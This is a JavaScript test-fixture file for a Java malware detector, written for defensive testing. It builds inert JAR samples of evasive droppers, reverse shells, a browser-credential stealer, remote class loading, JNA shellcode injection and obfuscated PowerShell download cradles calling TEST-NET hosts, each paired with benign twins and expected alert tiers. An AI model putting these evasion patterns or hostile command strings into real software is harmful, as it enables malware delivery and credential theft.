'use strict';
// ════════════════════════════════════════════════════════════════════════════
// java-evasions.js — inert Java samples that do what java-samples.js does in
// the ways an author hides it: split across classes, without the telling
// string, through a library or a JVM language instead of the JDK, in an
// archive built for tools to misread. Each has the benign twin it must not
// be confused with where a rule was widened for it.
//
// Same shape as java-samples.js: { file?, build() → Buffer, expect: tier,
// why?: RegExp of the reason, twinOf?: name }. Built with
// java-class-builder.js; the bytecode does not verify, hosts are TEST-NET
// or `.invalid`, and no payload exists.
// ════════════════════════════════════════════════════════════════════════════

const { classFile, jar, zip, manifest } = require('./java-class-builder.js');

const S = 'static', V = 'virtual', SP = 'special', I = 'interface';
const STR = 'Ljava/lang/String;';
const m = (name, desc, body) => Object.assign({ name, desc, access: 1 }, body);
const main = (body) => m('main', '([Ljava/lang/String;)V', Object.assign({ access: 9 }, body));
const MF = (cls) => ({ manifest: { 'Main-Class': cls } });
const call = (o, n, d, k) => [o, n, d || '()V', k || S];

const C = {
  url: ['java/net/URL', '<init>', `(${STR})V`, SP],
  open: ['java/net/URL', 'openStream', '()Ljava/io/InputStream;', V],
  openConn: ['java/net/URL', 'openConnection', '()Ljava/net/URLConnection;', V],
  connIn: ['java/net/URLConnection', 'getInputStream', '()Ljava/io/InputStream;', V],
  fos: ['java/io/FileOutputStream', '<init>', '(Ljava/io/File;)V', SP],
  temp: ['java/io/File', 'createTempFile', `(${STR}${STR})Ljava/io/File;`, S],
  copy: ['java/nio/file/Files', 'copy', '(Ljava/io/InputStream;Ljava/nio/file/Path;[Ljava/nio/file/CopyOption;)J', S],
  rt: ['java/lang/Runtime', 'getRuntime', '()Ljava/lang/Runtime;', S],
  exec: ['java/lang/Runtime', 'exec', `(${STR})Ljava/lang/Process;`, V],
  execA: ['java/lang/Runtime', 'exec', '([Ljava/lang/String;)Ljava/lang/Process;', V],
  pb: ['java/lang/ProcessBuilder', '<init>', '([Ljava/lang/String;)V', SP],
  pbStart: ['java/lang/ProcessBuilder', 'start', '()Ljava/lang/Process;', V],
  pIn: ['java/lang/Process', 'getInputStream', '()Ljava/io/InputStream;', V],
  pOut: ['java/lang/Process', 'getOutputStream', '()Ljava/io/OutputStream;', V],
  sock: ['java/net/Socket', '<init>', `(${STR}I)V`, SP],
  sIn: ['java/net/Socket', 'getInputStream', '()Ljava/io/InputStream;', V],
  sOut: ['java/net/Socket', 'getOutputStream', '()Ljava/io/OutputStream;', V],
  isEqual: ['java/security/MessageDigest', 'isEqual', '([B[B)Z', S],
  mdGet: ['java/security/MessageDigest', 'getInstance', `(${STR})Ljava/security/MessageDigest;`, S],
  digest: ['java/security/MessageDigest', 'digest', '([B)[B', V],
  sbInit: ['java/lang/StringBuilder', '<init>', '()V', SP],
  sbAppC: ['java/lang/StringBuilder', 'append', '(C)Ljava/lang/StringBuilder;', V],
  sbAppS: ['java/lang/StringBuilder', 'append', `(${STR})Ljava/lang/StringBuilder;`, V],
  sbStr: ['java/lang/StringBuilder', 'toString', `()${STR}`, V],
  urlLoader: ['java/net/URLClassLoader', '<init>', '([Ljava/net/URL;)V', SP],
  loadClass: ['java/lang/ClassLoader', 'loadClass', `(${STR})Ljava/lang/Class;`, V],
  getMethod: ['java/lang/Class', 'getMethod', `(${STR}[Ljava/lang/Class;)Ljava/lang/reflect/Method;`, V],
  invoke: ['java/lang/reflect/Method', 'invoke', '(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;', V],
  toURI: ['java/io/File', 'toURI', '()Ljava/net/URI;', V],
  toURL: ['java/net/URI', 'toURL', '()Ljava/net/URL;', V],
  res: ['java/lang/Class', 'getResourceAsStream', `(${STR})Ljava/io/InputStream;`, V],
  readAll: ['java/io/InputStream', 'readAllBytes', '()[B', V],
  b64: ['java/util/Base64$Decoder', 'decode', `(${STR})[B`, V],
};

// Bytecode, as javac lays it out.
const pushInt = (v) => (v >= -1 && v <= 5 ? [0x03 + v] : v >= -128 && v < 128 ? [0x10, v & 0xff] : [0x11, (v >> 8) & 0xff, v & 0xff]);
// new StringBuilder().append('c')... per char, as javac compiles `sb.append('c')`
const sbChars = (h, text) => {
  const out = [0xbb, ...h.u16(h.cls('java/lang/StringBuilder')), 0x59, 0xb7, ...h.u16(h.mref(...C.sbInit.slice(0, 3)))];
  for (const ch of text) out.push(...pushInt(ch.charCodeAt(0)), 0xb6, ...h.u16(h.mref(...C.sbAppC.slice(0, 3))));
  out.push(0xb6, ...h.u16(h.mref(...C.sbStr.slice(0, 3))), 0x57);
  return out;
};
// new StringBuilder().append("a").append("b").toString()
const sbStrs = (h, parts) => {
  const out = [0xbb, ...h.u16(h.cls('java/lang/StringBuilder')), 0x59, 0xb7, ...h.u16(h.mref(...C.sbInit.slice(0, 3)))];
  for (const p of parts) out.push(0x13, ...h.u16(h.str(p)), 0xb6, ...h.u16(h.mref(...C.sbAppS.slice(0, 3))));
  out.push(0xb6, ...h.u16(h.mref(...C.sbStr.slice(0, 3))), 0x57);
  return out;
};
// ldc "x" ; invokestatic Own.d(String)String  for each literal
const decoded = (h, owner, lits) => {
  const out = [];
  for (const s of lits) out.push(0x13, ...h.u16(h.str(s)), 0xb8, ...h.u16(h.mref(owner, 'd', `(${STR})${STR}`)), 0x57);
  return out;
};
const xor = (s, k) => [...s].map(c => String.fromCharCode(c.charCodeAt(0) ^ k)).join('');

// A static decoder: XORs the characters of what it is given (the shape
// JavaClass.read marks as `decodes`).
const decoderMethod = () => m('d', `(${STR})${STR}`, { access: 10,
  calls: [['java/lang/String', 'toCharArray', '()[C', V], ['java/lang/String', '<init>', '([C)V', SP]], code: () => [0x1b, 0x10, 0x2a, 0x82, 0x92, 0x55] });
const revShell = { name: 'com/example/svc/Updater', methods: [main({ strings: ['192.0.2.10', '/bin/sh'],
  calls: [C.sock, C.sIn, C.sOut, C.pb, C.pbStart, C.pIn, C.pOut] })] };

const E = {};

// ── Split across classes: what one class reaches through its calls ────────
E['split-dropper'] = { build: () => jar([
  { name: 'com/acme/tool/Main', methods: [main({ strings: ['http://203.0.113.7/files/update.exe'],
    calls: [call('com/acme/tool/Net', 'fetch', `(${STR})Ljava/io/File;`), call('com/acme/tool/Proc', 'run', '(Ljava/io/File;)V')] })] },
  { name: 'com/acme/tool/Net', methods: [m('fetch', `(${STR})Ljava/io/File;`, { access: 9, strings: ['upd', '.exe'], calls: [C.url, C.open, C.temp, C.fos] })] },
  { name: 'com/acme/tool/Proc', methods: [m('run', '(Ljava/io/File;)V', { access: 9, calls: [['java/io/File', 'getAbsolutePath', `()${STR}`, V], C.rt, C.exec] })] },
], MF('com.acme.tool.Main')), expect: 'high', why: /Downloads a file.*across classes/ };
// The same with an ordinary host and no executable's name in the URL: the
// classes call each other, but what passes between them is not seen.
E['split-dropper-plain-url'] = { build: () => jar([
  { name: 'com/acme/tool/Main', methods: [main({ strings: ['https://cdn.acme-tools.invalid.example.net/latest'],
    calls: [call('com/acme/tool/Net', 'fetch', `(${STR})Ljava/io/File;`), call('com/acme/tool/Proc', 'run', '(Ljava/io/File;)V')] })] },
  { name: 'com/acme/tool/Net', methods: [m('fetch', `(${STR})Ljava/io/File;`, { access: 9, calls: [C.url, C.open, C.temp, C.fos] })] },
  { name: 'com/acme/tool/Proc', methods: [m('run', '(Ljava/io/File;)V', { access: 9, calls: [C.rt, C.exec] })] },
], MF('com.acme.tool.Main')), expect: 'medium', why: /Downloads a file.*across classes/ };
E['split-dropper-3-hops'] = { build: () => jar([
  { name: 'com/acme/tool/Main', methods: [main({ calls: [call('com/acme/tool/App', 'start')] })] },
  { name: 'com/acme/tool/App', methods: [m('start', '()V', { access: 9, calls: [call('com/acme/tool/Svc', 'go')] })] },
  { name: 'com/acme/tool/Svc', methods: [m('go', '()V', { access: 9, strings: ['http://203.0.113.7/u.exe'],
    calls: [call('com/acme/tool/Net', 'fetch', `(${STR})Ljava/io/File;`), call('com/acme/tool/Proc', 'run', '(Ljava/io/File;)V')] })] },
  { name: 'com/acme/tool/Net', methods: [m('fetch', `(${STR})Ljava/io/File;`, { access: 9, calls: [C.url, C.open, C.temp, C.fos] })] },
  { name: 'com/acme/tool/Proc', methods: [m('run', '(Ljava/io/File;)V', { access: 9, calls: [C.rt, C.exec] })] },
], MF('com.acme.tool.Main')), expect: 'high', why: /across classes/ };
E['split-exec-wrapper'] = { build: () => jar([
  { name: 'com/acme/x/Main', methods: [main({ strings: ['http://203.0.113.7/a.exe', 'a.exe'], calls: [C.url, C.open, C.fos, call('com/acme/x/Sys', 'run', `(${STR})V`)] })] },
  { name: 'com/acme/x/Sys', methods: [m('run', `(${STR})V`, { access: 9, calls: [C.rt, C.exec] })] },
], MF('com.acme.x.Main')), expect: 'high', why: /across classes/ };
E['split-reverse-shell'] = { build: () => jar([
  { name: 'com/acme/svc/Client', methods: [main({ strings: ['198.51.100.9'],
    calls: [C.sock, C.sIn, C.sOut, call('com/acme/svc/Term', 'spawn', '()Ljava/lang/Process;'), C.pIn, C.pOut] })] },
  { name: 'com/acme/svc/Term', methods: [m('spawn', '()Ljava/lang/Process;', { access: 9, strings: ['/bin/sh', '-i'], calls: [C.pb, C.pbStart] })] },
], MF('com.acme.svc.Client')), expect: 'critical', why: /Reverse shell.*across classes/ };
E['split-remote-classload'] = { build: () => jar([
  { name: 'net/acme/mod/ModMain', interfaces: ['net/fabricmc/api/ModInitializer'], methods: [m('onInitialize', '()V', {
    strings: ['http://198.51.100.23/lib/core.jar'], calls: [C.url, call('net/acme/mod/Boot', 'load', '(Ljava/net/URL;)V')] })] },
  { name: 'net/acme/mod/Boot', methods: [m('load', '(Ljava/net/URL;)V', { access: 9, strings: ['dev.Core', 'run'], calls: [C.urlLoader, C.loadClass, C.getMethod, C.invoke] })] },
], { files: [['fabric.mod.json', '{"schemaVersion":1,"id":"acmemod","version":"1.0","entrypoints":{"main":["net.acme.mod.ModMain"]}}']] }),
expect: 'high', why: /remote URL.*across classes/ };
E['split-stealer'] = { build: () => {
  const filler = [];
  for (let i = 0; i < 60; i++) filler.push({ name: `com/acme/ui/W${i}`, methods: [] });
  return jar([...filler,
    { name: 'com/acme/x/Grab', methods: [m('grab', '()[B', { access: 9, strings: ['Google/Chrome/User Data/Default/Login Data', 'Local State', 'encrypted_key'],
      calls: [['java/nio/file/Files', 'readAllBytes', '(Ljava/nio/file/Path;)[B', S]] })] },
    { name: 'com/acme/x/Main', methods: [main({ strings: ['https://198.51.100.3/upload'], calls: [call('com/acme/x/Grab', 'grab', '()[B'), call('com/acme/x/Post', 'send', '([B)V')] })] },
    { name: 'com/acme/x/Post', methods: [m('send', '([B)V', { access: 9, calls: [C.url, C.openConn, ['java/net/HttpURLConnection', 'setDoOutput', '(Z)V', V],
      ['java/net/HttpURLConnection', 'getOutputStream', '()Ljava/io/OutputStream;', V]] })] },
  ], MF('com.acme.x.Main'));
}, expect: 'high', why: /credential stores/ };
// A plugin needs no manifest: its classes are one body of code all the same.
E['split-dropper-no-manifest'] = { build: () => zip([
  ['plugin.yml', 'name: Tool\nmain: com.acme.tool.Main\nversion: 1.0\n'],
  ['com/acme/tool/Main.class', classFile({ name: 'com/acme/tool/Main', methods: [main({ strings: ['http://203.0.113.7/files/update.exe'],
    calls: [call('com/acme/tool/Net', 'fetch', `(${STR})Ljava/io/File;`), call('com/acme/tool/Proc', 'run', '(Ljava/io/File;)V')] })] })],
  ['com/acme/tool/Net.class', classFile({ name: 'com/acme/tool/Net', methods: [m('fetch', `(${STR})Ljava/io/File;`, { access: 9, calls: [C.url, C.open, C.temp, C.fos] })] })],
  ['com/acme/tool/Proc.class', classFile({ name: 'com/acme/tool/Proc', methods: [m('run', '(Ljava/io/File;)V', { access: 9, calls: [C.rt, C.exec] })] })],
]), expect: 'high', why: /across classes/ };
// A class the JVM would reject (an unknown constant-pool tag) is read only
// in part, and that is said.
E['class-read-in-part'] = { file: 'Updater.class', build: () => { const b = classFile(revShell); b[10] = 2; return b; }, expect: 'medium', why: /read only in part/ };
// Through the archive's own types: an interface whose implementation runs
// the program, and a URLClassLoader subclass called by its own name.
E['split-through-interface'] = { build: () => jar([
  { name: 'com/acme/x/Main', methods: [main({ strings: ['http://203.0.113.7/a.exe', 'a.exe'], calls: [C.url, C.open, C.fos, ['com/acme/x/Runner', 'run', `(${STR})V`, I]] })] },
  { name: 'com/acme/x/Runner', access: 0x0601, methods: [m('run', `(${STR})V`, { access: 0x0401 })] },
  { name: 'com/acme/x/ExecRunner', interfaces: ['com/acme/x/Runner'], methods: [m('run', `(${STR})V`, { calls: [C.rt, C.exec] })] },
], MF('com.acme.x.Main')), expect: 'high', why: /across classes/ };
E['loader-subclass'] = { build: () => jar([
  { name: 'com/acme/x/Main', methods: [main({ strings: ['http://198.51.100.23/core.jar', 'dev.Core', 'run'],
    calls: [C.url, ['com/acme/x/L', '<init>', '([Ljava/net/URL;)V', SP], ['com/acme/x/L', 'loadClass', `(${STR})Ljava/lang/Class;`, V], C.getMethod, C.invoke] })] },
  { name: 'com/acme/x/L', superName: 'java/net/URLClassLoader', methods: [m('<init>', '([Ljava/net/URL;)V', { calls: [C.urlLoader] })] },
], MF('com.acme.x.Main')), expect: 'high', why: /remote URL/ };
// A plugin whose listener calls three helpers for unrelated things, each
// from a handler of its own: an update check (fetch), a log file (write), a
// backup command (exec). No helper writes what another fetched.
E['twin-split-unrelated-helpers'] = { twinOf: 'split-dropper', build: () => jar([
  { name: 'org/example/plug/Listener', methods: [
    m('onJoin', '()V', { calls: [call('org/example/plug/UpdateCheck', 'latest', `()${STR}`), call('org/example/plug/Messages', 'tr', `(${STR})${STR}`)] }),
    m('onChat', '()V', { calls: [call('org/example/plug/Log', 'line', `(${STR})V`), call('org/example/plug/Config', 'get', `(${STR})${STR}`)] }),
    m('onCommand', '()V', { calls: [call('org/example/plug/Backup', 'run'), call('org/example/plug/Config', 'get', `(${STR})${STR}`)] })] },
  { name: 'org/example/plug/UpdateCheck', methods: [m('latest', `()${STR}`, { access: 9, strings: ['https://api.example-plugins.invalid.dev/v1/version'],
    calls: [C.url, C.openConn, ['java/net/HttpURLConnection', 'getInputStream', '()Ljava/io/InputStream;', V]] })] },
  { name: 'org/example/plug/Log', methods: [m('line', `(${STR})V`, { access: 9, calls: [['java/io/FileWriter', '<init>', `(${STR}Z)V`, SP]] })] },
  { name: 'org/example/plug/Backup', methods: [m('run', '()V', { access: 9, strings: ['tar', '-czf'], calls: [C.pb, C.pbStart] })] },
  { name: 'org/example/plug/Config', methods: [m('get', `(${STR})${STR}`, { access: 9 })] },
  { name: 'org/example/plug/Messages', methods: [m('tr', `(${STR})${STR}`, { access: 9 })] },
], { files: [['plugin.yml', 'name: Example\nmain: org.example.plug.Listener\nversion: 1.0\n']] }), expect: 'low' };
// A shared helper everything calls is not followed: a command-line tool
// whose parser runs `git` for a version banner, beside its downloader.
E['twin-split-shared-helper'] = { twinOf: 'split-dropper', build: () => {
  const cmds = [];
  for (let i = 0; i < 10; i++) cmds.push({ name: `org/example/cli/Cmd${i}`, methods: [m('run', '()V', { calls: [call('org/example/cli/Util', 'fmt', `(${STR})${STR}`)] })] });
  return jar([...cmds,
    { name: 'org/example/cli/Main', methods: [main({ calls: [call('org/example/cli/Fetch', 'get'), call('org/example/cli/Util', 'fmt', `(${STR})${STR}`)] })] },
    { name: 'org/example/cli/Fetch', methods: [m('get', '()V', { access: 9, strings: ['https://data.example-cli.invalid.dev/index.json'], calls: [C.url, C.open, C.fos,
      call('org/example/cli/Util', 'fmt', `(${STR})${STR}`)] })] },
    { name: 'org/example/cli/Util', methods: [m('fmt', `(${STR})${STR}`, { access: 9, strings: ['git', 'describe'], calls: [C.pb, C.pbStart, C.pIn] })] },
  ], MF('org.example.cli.Main'));
}, expect: 'low' };

// ── A check of what was downloaded is one call ───────────────────────────
E['verified-download-run'] = { build: () => jar([{ name: 'com/acme/Installer', methods: [main({
  strings: ['http://203.0.113.7/files/svchost.exe', 'svchost', '.exe'], calls: [C.url, C.open, C.temp, C.fos, C.rt, C.exec, C.isEqual] })] }], MF('com.acme.Installer')),
expect: 'medium', why: /checks a digest/ };
// A package repository named, the real host built from characters.
E['repo-literal-decoy'] = { build: () => jar([{ name: 'com/acme/Installer', methods: [main({
  strings: ['https://repo1.maven.org/maven2/'], code: (h) => sbChars(h, 'http://203.0.113.7/a.exe'),
  calls: [C.url, C.open, C.temp, C.fos, C.rt, C.exec, C.mdGet, C.digest] })] }], MF('com.acme.Installer')), expect: 'high', why: /Downloads a file/ };

// ── Strings the code builds or decodes ────────────────────────────────────
E['shell-from-chars'] = { build: () => jar([{ name: 'com/acme/svc/Agent', methods: [main({ strings: ['198.51.100.9'],
  code: (h) => sbChars(h, '/bin/sh'), calls: [C.sock, C.sIn, C.sOut, C.pb, C.pbStart, C.pIn, C.pOut] })] }], MF('com.acme.svc.Agent')),
expect: 'critical', why: /Reverse shell/ };
E['shell-from-pieces'] = { build: () => jar([{ name: 'com/acme/svc/Agent', methods: [main({ strings: ['198.51.100.9'], code: (h) => sbStrs(h, ['/bi', 'n/sh']),
  calls: [C.sock, C.sIn, C.sOut, C.pb, C.pbStart, C.pIn, C.pOut] })] }], MF('com.acme.svc.Agent')), expect: 'critical', why: /Reverse shell/ };
E['shell-from-concat-recipe'] = { build: () => jar([{ name: 'com/acme/svc/Agent', methods: [main({ strings: ['198.51.100.9'],
  code: (h) => {
    const bsm = h.mh(6, 'java/lang/invoke/StringConcatFactory', 'makeConcatWithConstants',
      '(Ljava/lang/invoke/MethodHandles$Lookup;Ljava/lang/String;Ljava/lang/invoke/MethodType;Ljava/lang/String;[Ljava/lang/Object;)Ljava/lang/invoke/CallSite;');
    const y = h.indy('makeConcatWithConstants', `(${STR})${STR}`, bsm, [h.str('/bin/\u0001')]);
    return [0x13, ...h.u16(h.str('ba' + 'sh')), 0xba, ...h.u16(y), 0, 0, 0x57];
  },
  calls: [C.sock, C.sIn, C.sOut, C.pb, C.pbStart, C.pIn, C.pOut] })] }], MF('com.acme.svc.Agent')), expect: 'critical', why: /Reverse shell/ };
// No shell named at all (the command comes from the socket, or is
// decoded): the wiring is the remote shell.
E['remote-shell-no-string'] = { build: () => jar([{ name: 'com/acme/svc/Agent', methods: [main({ strings: ['198.51.100.9'],
  calls: [C.sock, C.sIn, C.sOut, C.rt, C.exec, C.pIn, C.pOut] })] }], MF('com.acme.svc.Agent')), expect: 'high', why: /runs programs and reads and writes their streams/ };
// A test runner talks to the JVM it forks over a loopback socket.
E['twin-fork-over-loopback'] = { twinOf: 'remote-shell-no-string', build: () => jar([{ name: 'org/example/test/ForkedRunner', methods: [m('fork', '()V', {
  strings: ['localhost', '-cp'], calls: [C.sock, C.sIn, C.sOut, C.pb, C.pbStart, C.pIn, C.pOut] })] }]), expect: 'low' };
E['remote-shell-xor'] = { build: () => jar([{ name: 'com/acme/svc/Agent', methods: [
  main({ code: (h) => decoded(h, 'com/acme/svc/Agent', [xor('198.51.100.9', 7), xor('/bin/sh', 7)]), calls: [C.sock, C.sIn, C.sOut, C.pb, C.pbStart, C.pIn, C.pOut] }),
  decoderMethod()] }], MF('com.acme.svc.Agent')), expect: 'high', why: /remote shell|ciphertext/ };
E['dropper-url-decoded'] = { build: () => jar([{ name: 'com/acme/Upd', methods: [
  main({ code: (h) => decoded(h, 'com/acme/Upd', [xor('http://203.0.113.7/a.exe', 5)]), calls: [C.url, C.open, C.temp, C.fos, C.rt, C.exec] }), decoderMethod()] }],
MF('com.acme.Upd')), expect: 'high', why: /Downloads a file|ciphertext/ };
E['dropper-url-from-resource'] = { build: () => jar([{ name: 'com/acme/Upd', methods: [main({ strings: ['/cfg.bin'],
  calls: [C.res, C.readAll, ['java/lang/String', '<init>', '([B)V', SP], C.url, C.open, C.temp, C.fos, C.rt, C.exec] })] }],
{ manifest: { 'Main-Class': 'com.acme.Upd' }, files: [['cfg.bin', Buffer.from('http://203.0.113.7/a.exe')]] }), expect: 'high', why: /URL it computes/ };
// A native helper copied out of the JAR and started: its URL is the
// class's own resource.
E['twin-bundled-helper'] = { twinOf: 'dropper-url-from-resource', build: () => jar([{ name: 'org/example/native/Helper', methods: [m('start', '()V', {
  strings: ['/bin/helper-linux-x64', 'helper'], calls: [['java/lang/Class', 'getResource', `(${STR})Ljava/net/URL;`, V], C.open, C.temp, C.fos,
    ['java/io/File', 'setExecutable', '(Z)Z', V], C.pb, C.pbStart] })] }]), expect: 'low' };
E['lolbin-in-pieces'] = { build: () => jar([{ name: 'com/acme/Run', methods: [main({
  code: (h) => sbStrs(h, ['power', 'shell -w hid', 'den -c IEX(New-Object Net.WebC', 'lient).Downlo', 'adString(\'http://203.0.113.7/a\')']),
  calls: [C.rt, C.exec] })] }], MF('com.acme.Run')), expect: 'high', why: /Runs/ };
E['lolbin-xor'] = { build: () => jar([{ name: 'com/acme/Run', methods: [
  main({ code: (h) => decoded(h, 'com/acme/Run', [xor('powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA', 3)]), calls: [C.rt, C.exec] }),
  decoderMethod()] }], MF('com.acme.Run')), expect: 'high', why: /ciphertext/ };
// A tool that translates its messages through a lookup and runs git.
E['twin-translated-exec'] = { twinOf: 'lolbin-xor', build: () => jar([{ name: 'org/example/vcs/Status', methods: [
  m('show', '()V', { code: (h) => decoded(h, 'org/example/vcs/I18n', ['status.clean', 'status.dirty', 'Working tree']), strings: ['git', 'status'], calls: [C.pb, C.pbStart, C.pIn] })] },
{ name: 'org/example/vcs/I18n', methods: [m('d', `(${STR})${STR}`, { access: 9, calls: [['java/util/ResourceBundle', 'getString', `(${STR})${STR}`, V]] })] }]), expect: 'low' };
E['string-encrypted-dropper'] = { build: () => {
  const lits = ['http://203.0.113.7/a.exe', 'a.exe', 'java.io.tmpdir', 'cmd /c start', 'Mozilla/5.0', 'GET', 'user.home', 'os.name', 'win', '.exe'].map(s => xor(s, 0x2a));
  return jar([{ name: 'com/acme/core/Service', methods: [main({ code: (h) => decoded(h, 'com/acme/core/Service', lits), calls: [C.url, C.open, C.fos, C.rt, C.exec] }), decoderMethod()] }],
    MF('com.acme.core.Service'));
}, expect: 'high', why: /ciphertext|Obfuscated/ };
E['define-from-base64-resource'] = { build: () => jar([{ name: 'com/acme/Boot', methods: [main({ strings: ['/data.txt', 'Main'],
  calls: [C.res, C.readAll, ['java/util/Base64', 'getDecoder', '()Ljava/util/Base64$Decoder;', S], ['java/util/Base64$Decoder', 'decode', '([B)[B', V],
    ['com/acme/Boot$L', 'defineClass', `(${STR}[BII)Ljava/lang/Class;`, V], C.getMethod, C.invoke] })] },
{ name: 'com/acme/Boot$L', superName: 'java/lang/ClassLoader', methods: [] }],
{ manifest: { 'Main-Class': 'com.acme.Boot' }, files: [['data.txt', 'yv66vgAAADQ=']] }), expect: 'high', why: /Base64-decoded/ };

// ── Through libraries and JVM languages ───────────────────────────────────
const dropVia = (fetch, write, exec, extra) => () => jar([{ name: 'com/acme/Up', methods: [main({ strings: ['http://203.0.113.7/a.exe', 'a.exe'],
  calls: [...(extra || []), ...fetch, ...write, ...exec] })] }], MF('com.acme.Up'));
const FILES_WRITE = call('java/nio/file/Files', 'write', '(Ljava/nio/file/Path;[B[Ljava/nio/file/OpenOption;)Ljava/nio/file/Path;');
E['kotlin-dropper'] = { build: dropVia([C.url, call('kotlin/io/TextStreamsKt', 'readBytes', '(Ljava/net/URL;)[B')], [call('kotlin/io/FilesKt', 'writeBytes', '(Ljava/io/File;[B)V')], [C.rt, C.exec]),
  expect: 'high', why: /Downloads a file/ };
E['commons-io-dropper'] = { build: dropVia([C.url, call('org/apache/commons/io/FileUtils', 'copyURLToFile', '(Ljava/net/URL;Ljava/io/File;)V')], [], [C.rt, C.exec]),
  expect: 'high', why: /Downloads a file/ };
E['httpclient-dropper'] = { build: dropVia([['org/apache/http/client/methods/HttpGet', '<init>', `(${STR})V`, SP],
  ['org/apache/http/impl/client/CloseableHttpClient', 'execute', '(Lorg/apache/http/client/methods/HttpUriRequest;)Lorg/apache/http/client/methods/CloseableHttpResponse;', V],
  call('org/apache/http/util/EntityUtils', 'toByteArray', '(Lorg/apache/http/HttpEntity;)[B')], [FILES_WRITE], [C.pb, C.pbStart]), expect: 'high', why: /Downloads a file/ };
E['okhttp-dropper'] = { build: dropVia([['okhttp3/Request$Builder', 'url', `(${STR})Lokhttp3/Request$Builder;`, V], ['okhttp3/Call', 'execute', '()Lokhttp3/Response;', I],
  ['okhttp3/ResponseBody', 'bytes', '()[B', V]], [FILES_WRITE], [C.rt, C.exec]), expect: 'high', why: /Downloads a file/ };
E['zt-exec-dropper'] = { build: dropVia([C.url, C.open], [C.fos], [['org/zeroturnaround/exec/ProcessExecutor', 'execute', '()Lorg/zeroturnaround/exec/ProcessResult;', V]]),
  expect: 'high', why: /Downloads a file/ };
E['pipeline-dropper'] = { build: dropVia([C.url, C.open], [C.fos], [call('java/lang/ProcessBuilder', 'startPipeline', '(Ljava/util/List;)Ljava/util/List;')]),
  expect: 'high', why: /Downloads a file/ };
E['desktop-open-dropper'] = { build: dropVia([C.url, C.open, C.temp], [C.fos], [call('java/awt/Desktop', 'getDesktop', '()Ljava/awt/Desktop;'), ['java/awt/Desktop', 'open', '(Ljava/io/File;)V', V]]),
  expect: 'high', why: /opens it with its default program/ };
E['method-reference-exec'] = { build: () => jar([{ name: 'com/acme/l/Run', methods: [main({ strings: ['http://203.0.113.7/a.exe', 'a.exe'], calls: [C.url, C.open, C.fos],
  code: (h) => {
    const bsm = h.mh(6, 'java/lang/invoke/LambdaMetafactory', 'metafactory', '(Ljava/lang/invoke/MethodHandles$Lookup;Ljava/lang/String;Ljava/lang/invoke/MethodType;Ljava/lang/invoke/MethodType;Ljava/lang/invoke/MethodHandle;Ljava/lang/invoke/MethodType;)Ljava/lang/invoke/CallSite;');
    const y = h.indy('apply', '(Ljava/lang/Runtime;)Ljava/util/function/Function;', bsm, [h.mh(5, 'java/lang/Runtime', 'exec', `(${STR})Ljava/lang/Process;`)]);
    return [0xba, ...h.u16(y), 0, 0, 0x57];
  } })] }], MF('com.acme.l.Run')), expect: 'high', why: /Downloads a file/ };
E['lookup-define-download'] = { build: dropVia([C.url, C.open, C.readAll], [], [call('java/lang/invoke/MethodHandles', 'lookup', '()Ljava/lang/invoke/MethodHandles$Lookup;'),
  ['java/lang/invoke/MethodHandles$Lookup', 'defineClass', '([B)Ljava/lang/Class;', V], ['java/lang/Class', 'getDeclaredConstructor', '([Ljava/lang/Class;)Ljava/lang/reflect/Constructor;', V],
  ['java/lang/reflect/Constructor', 'newInstance', '([Ljava/lang/Object;)Ljava/lang/Object;', V]]), expect: 'high', why: /loads it as classes/ };
E['unsafe-define-decrypted'] = { build: () => jar([{ name: 'com/acme/Run', methods: [main({ strings: ['/x.dat', 'AES'],
  calls: [C.res, C.readAll, ['javax/crypto/Cipher', 'doFinal', '([B)[B', V], ['sun/misc/Unsafe', 'defineAnonymousClass', '(Ljava/lang/Class;[B[Ljava/lang/Object;)Ljava/lang/Class;', V],
    ['java/lang/Class', 'newInstance', '()Ljava/lang/Object;', V]] })] }], MF('com.acme.Run')), expect: 'high', why: /decrypted bytes/ };
const K32 = '(Lcom/sun/jna/Pointer;JII)Lcom/sun/jna/Pointer;';
E['jna-shellcode-by-name'] = { build: () => jar([{ name: 'com/acme/n/Inj', methods: [main({ strings: ['kernel32', 'VirtualAlloc', 'CreateThread'],
  calls: [call('com/sun/jna/NativeLibrary', 'getInstance', `(${STR})Lcom/sun/jna/NativeLibrary;`), ['com/sun/jna/Function', 'getFunction', `(${STR}${STR})Lcom/sun/jna/Function;`, S],
    ['com/sun/jna/Function', 'invoke', '(Ljava/lang/Class;[Ljava/lang/Object;)Ljava/lang/Object;', V], ['com/sun/jna/Pointer', 'write', '(J[BII)V', V]] })] }], MF('com.acme.n.Inj')),
expect: 'high', why: /shellcode/ };
E['jna-shellcode-interface'] = { build: () => jar([
  { name: 'com/acme/n/Inj', methods: [main({ strings: ['kernel32'], calls: [call('com/sun/jna/Native', 'load', `(${STR}Ljava/lang/Class;)Lcom/sun/jna/Library;`),
    ['com/acme/n/K32', 'VirtualAlloc', K32, I], ['com/acme/n/K32', 'CreateThread', '(Lcom/sun/jna/Pointer;ILcom/sun/jna/Pointer;Lcom/sun/jna/Pointer;ILcom/sun/jna/Pointer;)Lcom/sun/jna/Pointer;', I],
    ['com/sun/jna/Pointer', 'write', '(J[BII)V', V]] })] },
  { name: 'com/acme/n/K32', access: 0x0601, interfaces: ['com/sun/jna/Library'], methods: [m('VirtualAlloc', K32, { access: 0x0401 })] },
], MF('com.acme.n.Inj')), expect: 'high', why: /shellcode/ };
// A JNA user that reads memory information and the system time.
E['twin-jna-sysinfo'] = { twinOf: 'jna-shellcode-interface', build: () => jar([
  { name: 'org/example/sys/Info', methods: [m('read', '()V', { strings: ['kernel32'], calls: [call('com/sun/jna/Native', 'load', `(${STR}Ljava/lang/Class;)Lcom/sun/jna/Library;`),
    ['org/example/sys/K32', 'GlobalMemoryStatusEx', '(Lcom/sun/jna/Structure;)Z', I], ['org/example/sys/K32', 'VirtualQuery', K32, I], ['org/example/sys/K32', 'GetSystemTime', '(Lcom/sun/jna/Structure;)V', I]] })] },
  { name: 'org/example/sys/K32', access: 0x0601, interfaces: ['com/sun/jna/Library'], methods: [] },
]), expect: 'low' };
E['script-engine-runtime'] = { build: () => jar([{ name: 'com/acme/s/Run', methods: [main({
  strings: ['nashorn', "var r = Java.type('java.lang.Runtime'); r.getRuntime().exec('cmd /c calc');"],
  calls: [['javax/script/ScriptEngineManager', '<init>', '()V', SP], ['javax/script/ScriptEngineManager', 'getEngineByName', `(${STR})Ljavax/script/ScriptEngine;`, V],
